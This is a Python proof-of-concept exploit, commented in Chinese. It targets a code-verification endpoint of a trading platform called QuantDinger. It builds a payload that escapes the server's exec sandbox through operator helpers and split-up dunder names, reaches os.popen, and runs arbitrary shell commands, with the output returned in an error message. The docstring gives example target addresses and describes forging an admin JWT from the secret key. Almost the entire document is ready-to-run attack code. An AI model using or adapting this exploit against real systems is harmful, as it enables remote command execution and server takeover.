#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
QuantDinger v3.x /api/indicator/verifyCode safe_exec 沙箱逃逸 -> os.popen 命令执行
漏洞点: Flask 进程内 exec 用户 code；safe_exec 黑名单放行 operator，
        且未拦 attrgetter/itemgetter/methodcaller，dunder 字符串拼接可绕过文本扫描。
回显: raise Exception('OUT>>>'+out) 把命令输出塞进错误 msg 返回。

用法:
  python3 poc.py http://172.18.0.4:5000 "<ADMIN_JWT>" "id; hostname; uname -a"
  python3 poc.py http://sharon-token.com:8888 "<ADMIN_JWT>" "ls -la /app"

前置:
  1. 接口可达（未授权访问返回 401 即说明路由存在）
  2. admin JWT:
     - 登录: POST /api/auth/login {"username":"<ADMIN>","password":"<REDACTED>"}
     - 或 SECRET_KEY 自签 HS256: {"exp":now+24h,"iat":now,"sub":"<ADMIN>","user_id":1,"role":"admin"}
       (不包含 token_version，改密/重登后仍返回 200)
"""
import sys
import requests


def build_code(cmd: str) -> str:
    # 注意: cmd 用 repr 注入，避免引号截断 payload
    return (
        "import operator\n"
        "subs = operator.methodcaller('__'+'sub'+'classes'+'__')(object)\n"
        "osmod = None\n"
        "for c in subs:\n"
        "    try:\n"
        "        g = operator.attrgetter('__init__.'+'__'+'glob'+'als'+'__')(c)\n"
        "    except Exception:\n"
        "        continue\n"
        "    try:\n"
        "        osmod = operator.itemgetter('os')(g)\n"
        "    except Exception:\n"
        "        continue\n"
        "    if osmod:\n"
        "        break\n"
        "h = operator.methodcaller('popen', %r)(osmod)\n"
        "raise Exception('OUT>>>' + h.read())\n" % (cmd,)
    )


def baseline(base: str, jwt: str) -> None:
    """阴性对照：确认 code 在服务端进程内执行"""
    r = requests.post(
        base.rstrip("/") + "/api/indicator/verifyCode",
        headers={"Authorization": "Bearer " + jwt},
        json={"code": 'output = {"plots": [], "signals": []}'},
        timeout=30,
    )
    print("[baseline] HTTP %s %s" % (r.status_code, r.text[:200]))


def run(base: str, jwt: str, cmd: str) -> str:
    r = requests.post(
        base.rstrip("/") + "/api/indicator/verifyCode",
        headers={"Authorization": "Bearer " + jwt},
        json={"code": build_code(cmd)},
        timeout=60,
    )
    print("[exploit] HTTP %s" % r.status_code)
    try:
        msg = r.json().get("msg", "")
    except Exception:
        msg = r.text
    if "OUT>>>" in msg:
        out = msg.split("OUT>>>", 1)[1]
        print("[cmd out]\n" + out)
        return out
    print("[!] 未拿到回显，原始返回:\n" + msg[:1000])
    return ""


if __name__ == "__main__":
    if len(sys.argv) < 4:
        print(__doc__)
        sys.exit(1)
    b, t, c = sys.argv[1], sys.argv[2], sys.argv[3]
    baseline(b, t)
    run(b, t, c)
